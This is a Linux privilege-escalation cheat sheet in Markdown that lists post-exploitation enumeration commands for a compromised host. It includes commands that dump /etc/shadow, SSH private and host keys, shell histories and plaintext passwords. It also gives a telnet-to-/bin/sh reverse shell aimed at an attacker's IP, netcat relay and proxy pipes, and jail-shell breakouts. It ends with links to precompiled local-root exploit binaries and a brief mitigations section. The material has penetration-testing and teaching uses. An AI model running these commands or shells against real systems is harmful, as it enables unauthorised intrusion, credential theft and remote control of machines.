
# Operating System
## What's the distribution type? What version?
1.cat /etc/issue <br />
2.cat /etc/*-<br />
3.  cat /etc/lsb-release      # Debian <br />
4.  cat /etc/redhat-release   # Redhat based <br />

## What's the kernel version? Is it 64-bit?
1.cat /proc/version<br />
2.uname -a <br />
3.uname -mrs <br />
4.rpm -q kernel <br />
5.dmesg | grep Linux <br />
6.ls /boot | grep vmlinuz- <br />
## What can be learnt from the environmental variables? 
1.cat /etc/profile <br />
2.cat /etc/bashrc <br />
3.cat ~/.bash_profile <br />
4.cat ~/.bashrc <br />
5.cat ~/.bash_logout <br />
6.env <br /> 
7.set <br /> 
## Is there a printer?
1.lpstat -a <br />
# Applications & Services <br />
## What services are running? Which service has which user privilege? 
1.ps aux <br />
2.ps -ef <br />
3.top <br /> 
4.cat /etc/services <br />
## Which service(s) are been running by root? Of these services, which are vulnerable - it's worth a double check!
1.ps aux | grep root <br />
2.ps -ef | grep root <br />
## What applications are installed? What version are they? Are they currently running?
1.ls -alh /usr/bin/ <br />
2.ls -alh /sbin/ <br />
3.dpkg -l <br />
4.rpm -qa <br />
5.ls -alh /var/cache/apt/archivesO <br />
6.ls -alh /var/cache/yum/ <br />
## Any of the service(s) settings misconfigured? Are any (vulnerable) plugins attached?
1.cat /etc/syslog.conf <br />
2.cat /etc/chttp.conf <br />
3.cat /etc/lighttpd.conf <br />
4.cat /etc/cups/cupsd.conf <br />
5.cat /etc/inetd.conf <br />
6.cat /etc/apache2/apache2.conf <br />
7.cat /etc/my.conf <br />
8.cat /etc/httpd/conf/httpd.conf <br />
9.cat /opt/lampp/etc/httpd.conf <br />
10.ls -aRl /etc/ | awk '$1 ~ /^.*r.*/ <br />
## What jobs are scheduled?
1.crontab -l <br />
2.ls -alh /var/spool/cron <br />
3.ls -al /etc/ | grep cron <br />
4.ls -al /etc/cron* <br />
5.cat /etc/cron* <br />
6.cat /etc/at.allow <br />
7.cat /etc/at.deny <br />
8.cat /etc/cron.allow <br />
9.cat /etc/cron.deny <br />
10.cat /etc/crontab <br />
11.cat /etc/anacrontab <br />
12.cat /var/spool/cron/crontabs/root <br />
## Any plain text usernames and/or passwords? <br />
1.grep -i user [filename] <br />
2.grep -i pass [filename] <br />
3.grep -C 5 "password" [filename]
4.find . -name "*.php" -print0 | xargs -0 grep -i -n "var $password"   # Joomla <br />
# Communications & Networking
## What NIC(s) does the system have? Is it connected to another network? 
1./sbin/ifconfig -a <br />
2.cat /etc/network/interfaces <br />
3.cat /etc/sysconfig/network <br />
## What are the network configuration settings? What can you find out about this network? DHCP server? DNS server? Gateway?
1.cat /etc/resolv.conf <br />
2.cat /etc/sysconfig/network <br />
3.cat /etc/networks <br />
4.iptables -L <br />
5.hostname <br />
6.dnsdomainname <br />
## What other users & hosts are communicating with the system?
1.lsof -i <br />
2.lsof -i :80 <br />
3.grep 80 /etc/services <br />
4.netstat -antup <br />
5.netstat -antpx <br />
6.netstat -tulpn <br />
7.chkconfig --list <br />
8.chkconfig --list | grep 3:on <br />
9.last <br />
10.w <br />
## Whats cached? IP and/or MAC addresses
1.arp -e <br />
2.route<br />
3./sbin/route -nee
## Is packet sniffing possible? What can be seen? Listen to live traffic
### Note: tcpdump tcp dst [ip] [port] and tcp dst [ip] [port]
1.Example: tcpdump tcp dst 192.168.1.7 80 and tcp dst 10.5.5.252 21 <br />
## Have you got a shell? Can you interact with the system?
### Note: http://lanmaster53.com/2011/05/7-linux-shells-using-built-in-tools/
1.nc -lvp 4444    # Attacker. Input (Commands)<br />
2.nc -lvp 4445    # Attacker. Ouput (Results)<br />
3.telnet [atackers ip] 44444 | /bin/sh | [local ip] 44445    # On the targets system. Use the attackers IP!
## Is port forwarding possible? Redirect and interact with traffic from another view
 ### Note: http://www.boutell.com/rinetd/
###  Note: http://www.howtoforge.com/port-forwarding-with-rinetd-on-debian-etch

###  Note: http://downloadcenter.mcafee.com/products/tools/foundstone/fpipe2_1.zip
###  Note: FPipe.exe -l [local port] -r [remote port] -s [local port] [local IP]
1.Example:FPipe.exe -l 80 -r 80 -s 80 192.168.1.7<br />
### Note: ssh -[L/R] [local port]:[remote ip]:[remote port] [local user]@[local ip]
1.ssh -L 8080:127.0.0.1:80 root@192.168.1.7    # Local Port<br />
2.ssh -R 8080:127.0.0.1:80 root@192.168.1.7    # Remote Port<br />
### Note: mknod backpipe p ; nc -l -p [remote port] < backpipe | nc [local IP] [local port] >backpipe
1.mknod backpipe p ; nc -l -p 8080 < backpipe | nc 10.5.5.151 80 >backpipe    # Port Relay<br />
2.mknod backpipe p ; nc -l -p 8080 0 & < backpipe | tee -a inflow | nc localhost 80 | tee -a outflow 1>backpipe    # Proxy (Port 80 to 8080)<br />
3.mknod backpipe p ; nc -l -p 8080 0 & < backpipe | tee -a inflow | nc localhost 80 | tee -a outflow & 1>backpipe    # Proxy monitor (Port 80 to 8080)<br />
## Is tunnelling possible? Send commands locally, remotely
1.ssh -D 127.0.0.1:9050 -N [username]@[ip]<br />
2.proxychains ifconfig<br />
# Confidential Information & Users
## Who are you? Who is logged in? Who has been logged in? Who else is there? Who can do what?
1.id<br />
2.who<br />
3.w<br />
4.last<br />
5.cat /etc/passwd | cut -d: -f1    # List of users<br />
6.grep -v -E "^#" /etc/passwd | awk -F: '$3 == 0 { print $1}'   # List of super users<br />
7.awk -F: '($3 == "0") {print}' /etc/passwd   # List of super users<br />
8.cat /etc/sudoers<br />
9.sudo -l<br />
## What sensitive files can be found?
1.cat /etc/passwd<br />
2.cat /etc/group<br />
3.cat /etc/shadow<br />
4.ls -alh /var/mail/<br />
## Anything "interesting" in the home directorie(s)? If it's possible to access
1.ls -ahlR /root/<br />
2.ls -ahlR /home/<br />
## Are there any passwords in; scripts, databases, configuration files or log files? Default paths and locations for passwords
1.cat /var/apache2/config.inc<br />
2.cat /var/lib/mysql/mysql/user.MYD<br />
3.cat /root/anaconda-ks.cfg<br />
## What has the user being doing? Is there any password in plain text? What have they been edting?
1.cat ~/.bash_history<br />
2.cat ~/.nano_history<br />
3.cat ~/.atftp_history<br />
4.cat ~/.mysql_history<br />
5.cat ~/.php_history<br />
## What user information can be found?
1.cat ~/.bashrc<br />
2.cat ~/.profile<br />
3.cat /var/mail/root<br />
4.cat /var/spool/mail/root<br />
## Can private-key information be found?
1.cat ~/.ssh/authorized_keys<br />
2.cat ~/.ssh/identity.pub<br />
3.cat ~/.ssh/identity<br />
4.cat ~/.ssh/id_rsa.pub<br />
5.cat ~/.ssh/id_rsa<br />
6.cat ~/.ssh/id_dsa.pub<br />
7.cat ~/.ssh/id_dsa<br />
8.cat /etc/ssh/ssh_config<br />
9.cat /etc/ssh/sshd_config<br />
10.cat /etc/ssh/ssh_host_dsa_key.pub<br />
11.cat /etc/ssh/ssh_host_dsa_key<br />
12.cat /etc/ssh/ssh_host_rsa_key.pub<br />
13.cat /etc/ssh/ssh_host_rsa_key<br />
14.cat /etc/ssh/ssh_host_key.pub<br />
15.cat /etc/ssh/ssh_host_key<br />
# File Systems
## Which configuration files can be written in /etc/? Able to reconfigure a service?
1.ls -aRl /etc/ | awk '$1 ~ /^.*w.*/' 2>/dev/null     # Anyone<br />
2.ls -aRl /etc/ | awk '$1 ~ /^..w/' 2>/dev/null       # Owner<br />
3.ls -aRl /etc/ | awk '$1 ~ /^.....w/' 2>/dev/null    # Group<br />
4.ls -aRl /etc/ | awk '$1 ~ /w.$/' 2>/dev/null        # Other<br />

5.find /etc/ -readable -type f 2>/dev/null               # Anyone<br />
6.find /etc/ -readable -type f -maxdepth 1 2>/dev/null   # Anyone<br />
## What can be found in /var/ ?
1.ls -alh /var/log<br />
2.ls -alh /var/mail<br />
3.ls -alh /var/spool<br />
4.ls -alh /var/spool/lpd<br />
5.ls -alh /var/lib/pgsql<br />
6.ls -alh /var/lib/mysql<br />
7.cat /var/lib/dhcp3/dhclient.leases<br />
## Any settings/files (hidden) on website? Any settings file with database information?
1.ls -alhR /var/www/<br />
2.ls -alhR /srv/www/htdocs/<br />
3.ls -alhR /usr/local/www/apache22/data/<br />
4.ls -alhR /opt/lampp/htdocs/<br />
5.ls -alhR /var/www/html/<br />
## Is there anything in the log file(s) (Could help with "Local File Includes"!)
1.cat /etc/httpd/logs/access_log<br />
2.cat /etc/httpd/logs/access.log<br />
3.cat /etc/httpd/logs/error_log<br />
4.cat /etc/httpd/logs/error.log<br />
5.cat /var/log/apache2/access_log<br />
6.cat /var/log/apache2/access.log<br />
7.cat /var/log/apache2/error_log<br />
8.cat /var/log/apache2/error.log<br />
9.cat /var/log/apache/access_log<br />
10.cat /var/log/apache/access.log<br />
11.cat /var/log/auth.log<br />
12.cat /var/log/chttp.log<br />
13.cat /var/log/cups/error_log<br />
14.cat /var/log/dpkg.log<br />
15.cat /var/log/faillog<br />
16.cat /var/log/httpd/log<br />
18.cat /var/log/httpd/access.log<br />
19.cat /var/log/httpd/error_log<br />
20.cat /var/log/httpd/error.log<br />
21.cat /var/log/lastlog<br />
22.cat /var/log/lighttpd/access.log<br />
23.cat /var/log/lighttpd/error.log<br />
24.cat /var/log/lighttpd/lighttpd.access.log<br />
25.cat /var/log/lighttpd/lighttpd.error.log<br />
26.cat /var/log/messages<br />
27.cat /var/log/secure<br />
28.cat /var/log/syslog<br />
29.cat /var/log/wtmp<br />
30.cat /var/log/xferlog<br />
31.cat /var/log/yum.log<br />
32.cat /var/run/utmp<br />
33.cat /var/webmin/miniserv.log<br />
34.cat /var/www/logs/access_log<br />
35.cat /var/www/logs/access.log<br />
36.ls -alh /var/lib/dhcp3/<br />
37.ls -alh /var/log/postgresql/<br />
38.ls -alh /var/log/proftpd/<br />
39.ls -alh /var/log/samba/<br />

### Note: auth.log, boot, btmp, daemon.log, debug, dmesg, kern.log, mail.info, mail.log, mail.warn, messages, syslog, udev, wtmp
## If commands are limited, you break out of the "jail" shell?
1.python -c 'import pty;pty.spawn("/bin/bash")'<br />
2.echo os.system('/bin/bash')<br />
3./bin/sh -i<br />
## How are file-systems mounted?
1.mount<br />
2.df -h<br />
## Are there any unmounted file-systems?
1.cat /etc/fstab<br />
## What "Advanced Linux File Permissions" are used? Sticky bits, SUID & GUID

1.find / -perm -1000 -type d 2>/dev/null   # Sticky bit - Only the owner of the directory or the owner of a file can delete or rename here.<br />
2.find / -perm -g=s -type f 2>/dev/null    # SGID (chmod 2000) - run as the group, not the user who started it.<br />
3.find / -perm -u=s -type f 2>/dev/null    # SUID (chmod 4000) - run as the owner, not the user who started it.<br />

4.find / -perm -g=s -o -perm -u=s -type f 2>/dev/null    # SGID or SUID<br />
for i in `locate -r "bin$"`; do find $i \( -perm -4000 -o -perm -2000 \) -type f 2>/dev/null; done    # Looks in 'common' places: /bin, /sbin, /usr/bin, /usr/sbin, /usr/local/bin, /usr/local/sbin and any other *bin, for SGID or SUID (Quicker search)<br />

 ### find starting at root (/), SGID or SUID, not Symbolic links, only 3 folders deep, list with more detail and hide any errors (e.g. permission denied)
5. find / -perm -g=s -o -perm -4000 ! -type l -maxdepth 3 -exec ls -ld {} \; 2>/dev/null<br />
## Where can written to and executed from? A few 'common' places: /tmp, /var/tmp, /dev/shm
1.find / -writable -type d 2>/dev/null      # world-writeable folders<br />
2.find / -perm -222 -type d 2>/dev/null     # world-writeable folders<br />
3.find / -perm -o w -type d 2>/dev/null     # world-writeable folders<br />

4.find / -perm -o x -type d 2>/dev/null     # world-executable folders<br />

5.find / \( -perm -o w -perm -o x \) -type d 2>/dev/null   # world-writeable & executable folders<br />
## Any "problem" files? Word-writeable, "nobody" files
1.find / -xdev -type d \( -perm -0002 -a ! -perm -1000 \) -print   # world-writeable files<br />
2.find /dir -xdev \( -nouser -o -nogroup \) -print   # Noowner files<br />
# Preparation & Finding Exploit Code
## What development tools/languages are installed/supported?
1.find / -name perl*<br />
2.find / -name python*<br />
3.find / -name gcc*<br />
4.find / -name cc<br />
## How can files be uploaded?
1.find / -name wget<br />
2.find / -name nc*<br />
3.find / -name netcat*<br />
4.find / -name tftp*<br />
5.find / -name ftp<br />
# Finding exploit code
http://www.exploit-db.com<br />

http://1337day.com<br />

http://www.securiteam.com<br />

http://www.securityfocus.com<br />

http://www.exploitsearch.net<br />

http://metasploit.com/modules/<br />

http://securityreason.com<br />

http://seclists.org/fulldisclosure/<br />

http://www.google.com<br />

# Finding more information regarding the exploit
http://www.cvedetails.com<br />

http://packetstormsecurity.org/files/cve/[CVE]<br />

http://cve.mitre.org/cgi-bin/cvename.cgi?name=[CVE]<br />

http://www.vulnview.com/cve-details.php?cvename=[CVE]<br />

# (Quick) "Common" exploits. Warning. Pre-compiled binaries files. Use at your own risk
http://web.archive.org/web/20111118031158/http://tarantula.by.ru/localroot/<br />

http://www.kecepatan.66ghz.com/file/local-root-exploit-priv9/<br />
# Mitigations
Is any of the above information easy to find?<br />
Try doing it! Setup a cron job which automates script(s) and/or 3rd party products<br />

Is the system fully patched?<br />
Kernel, operating system, all applications, their plugins and web services<br />

1.apt-get update && apt-get upgrade<br />
2.yum update<br />
Are services running with the minimum level of privileges required?<br />
For example, do you need to run MySQL as root?<br />

Scripts Can any of this be automated?!<br />
http://pentestmonkey.net/tools/unix-privesc-check/<br />

http://labs.portcullis.co.uk/application/enum4linux/<br />
http://bastille-linux.sourceforge.net<br />

Other (quick) guides & Links<br />
Enumeration<br />
http://www.0daysecurity.com/penetration-testing/enumeration.html<br />

http://www.microloft.co.uk/hacking/hacking3.htm<br />

Misc<br />
http://jon.oberheide.org/files/stackjacking-infiltrate11.pdf<br />

http://pentest.cryptocity.net/files/operations/2009/post_exploitation_fall09.pdf<br />

http://insidetrust.blogspot.com/2011/04/quick-guide-to-linux-privilege.html<br />



